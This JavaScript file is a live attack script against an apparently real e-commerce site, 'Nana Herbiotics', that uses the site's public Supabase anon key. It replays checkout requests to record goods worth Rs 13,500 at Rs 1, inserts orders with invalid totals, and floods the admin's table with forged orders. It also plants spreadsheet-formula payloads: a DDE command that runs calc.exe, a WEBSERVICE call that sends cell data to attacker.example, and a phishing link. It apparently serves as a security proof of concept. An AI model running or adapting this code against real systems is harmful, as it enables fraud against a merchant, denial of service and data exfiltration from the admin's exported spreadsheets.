/*
 * LIVE ATTACK — Nana Herbiotics, V1 (price tampering + order forgery)
 * Attacker capability: ONLY the public anon key (already in the site's JS bundle).
 * No login, no admin, no service_role. This is exactly what any visitor can do
 * by replaying the checkout request the browser already sends.
 *
 * PostgREST returns HTTP 201 only when a row actually passes the INSERT policy
 * and is stored — so a 201 here = the forged order is now in the admin's table.
 */
const URL = process.env.SUPABASE_URL;
const KEY = process.env.SUPABASE_ANON_KEY;
if (!URL || !KEY) { console.error("Set SUPABASE_URL and SUPABASE_ANON_KEY (anon key) env vars first."); process.exit(1); }
const h = { apikey: KEY, Authorization: `Bearer ${KEY}`, 'Content-Type': 'application/json' };

async function placeOrder(order, { echo = false } = {}) {
  const r = await fetch(`${URL}/rest/v1/orders`, {
    method: 'POST',
    headers: { ...h, Prefer: echo ? 'return=representation' : 'return=minimal' },
    body: JSON.stringify(order),
  });
  const text = await r.text();
  return { status: r.status, ok: r.ok, body: text };
}

const now = () => new Date().toISOString();
const ref = (tag) => `NH-DEMO-${tag}-${Math.random().toString(36).slice(2, 6).toUpperCase()}`;

(async () => {
  console.log('================ V1a: PRICE TAMPERING ================');
  // A real cart: 10x Herbal Shampoo @900 + 10x Acne Soap @450 = Rs 13,500.
  // The attacker edits the client-sent totals to Rs 1 before the request goes out.
  const realItems = [
    { name: 'Herbal Shampoo', size: '250ml', qty: 10, price: 900 },
    { name: 'Acne Soap', size: '100g', qty: 10, price: 450 },
  ];
  const honestSubtotal = realItems.reduce((s, p) => s + p.price * p.qty, 0); // 13500
  const tampered = {
    order_id: ref('TAMPER'),
    customer_name: 'Attacker (price tamper)',
    customer_email: 'attacker@example.com',
    customer_phone: '0300-0000000',
    products: realItems,          // real goods...
    subtotal: 1,                  // ...but Rs 1 recorded
    delivery: 0,
    total: 1,                     // server never recomputes
    city: 'Karachi',
    address: 'Somewhere',
    notes: `Honest subtotal should be Rs ${honestSubtotal}`,
  };
  // The real app inserts with return=minimal (orders.ts has no .select()), so we do too.
  const t = await placeOrder(tampered, { echo: false });
  console.log(`POST tampered order (as the app sends it) -> HTTP ${t.status} (${t.ok ? 'ACCEPTED & STORED' : 'rejected'})`);
  console.log(`   goods really worth Rs ${honestSubtotal}, recorded total = Rs ${tampered.total}`);
  // Aside: asking the server to echo the row back (return=representation) is blocked
  // by the admin-only SELECT policy — a GOOD control that does NOT stop the insert.
  const echoed = await placeOrder({ ...tampered, order_id: ref('TAMPER') }, { echo: true });
  console.log(`   (same insert with return=representation -> HTTP ${echoed.status}: read-back blocked by admin-only SELECT, insert itself still allowed)`);

  console.log('\n================ V1b: NO SERVER-SIDE VALIDATION ================');
  // The server accepts physically impossible orders too.
  const garbage = [
    { label: 'negative total (Rs -9999)', total: -9999, subtotal: -9999 },
    { label: 'zero total on real goods', total: 0, subtotal: 0 },
    { label: 'total != subtotal+delivery', subtotal: 5, delivery: 5, total: 999999 },
  ];
  for (const g of garbage) {
    const o = {
      order_id: ref('BADMATH'),
      customer_name: 'Attacker', customer_email: 'a@b.c', customer_phone: '03000000000',
      products: realItems, subtotal: g.subtotal ?? 1, delivery: g.delivery ?? 0, total: g.total,
      city: 'X', address: 'Y', notes: g.label,
    };
    const r = await placeOrder(o);
    console.log(`   ${g.label.padEnd(32)} -> HTTP ${r.status} (${r.ok ? 'ACCEPTED' : 'rejected'})`);
  }

  console.log('\n================ V1c: ORDER FORGERY / FLOODING ================');
  // No auth + no rate limit = fill the admin's order table (and EmailJS inbox).
  const N = 15;
  let ok = 0;
  const t0 = Date.now();
  await Promise.all(
    Array.from({ length: N }, async (_, i) => {
      const r = await placeOrder({
        order_id: ref('FLOOD'),
        customer_name: `Ghost #${i}`, customer_email: `ghost${i}@example.com`,
        customer_phone: '03001112222', products: realItems,
        subtotal: 1, delivery: 0, total: 1, city: 'Nowhere', address: 'N/A', notes: 'forged',
      });
      if (r.ok) ok++;
    }),
  );
  console.log(`   ${ok}/${N} forged orders accepted in ${Date.now() - t0} ms (one anon client, no login)`);

  console.log('\n================ V2 (live): MALICIOUS ORDER FOR THE EXPORT ================');
  // Anon plants a formula payload in a free-form field. It sits in the orders
  // table until the admin clicks "Export to Excel" (demonstrated offline in poc.cjs).
  const evil = await placeOrder({
    order_id: ref('CSVINJ'),
    customer_name: "=cmd|'/C calc.exe'!A1",
    customer_email: '=WEBSERVICE("http://attacker.example/x?c="&A1)',
    customer_phone: '03001234567', products: realItems,
    subtotal: 1, delivery: 0, total: 1, city: 'Lahore',
    address: '=HYPERLINK("https://evil.example/verify","Verify delivery")', notes: 'pwn',
  });
  console.log(`   POST order with formula payloads -> HTTP ${evil.status} (${evil.ok ? 'STORED — will land in the admin export' : 'rejected'})`);

  console.log('\n================ CONTROL: can the attacker READ others\' orders? ================');
  const read = await fetch(`${URL}/rest/v1/orders?select=*`, { headers: h });
  const rows = JSON.parse(await read.text() || '[]');
  console.log(`   GET /orders as anon -> HTTP ${read.status}, ${rows.length} rows visible`);
  console.log('   (0 = admin-only SELECT policy holds; the forged rows ARE stored, attacker just can\'t read them back)');
})();
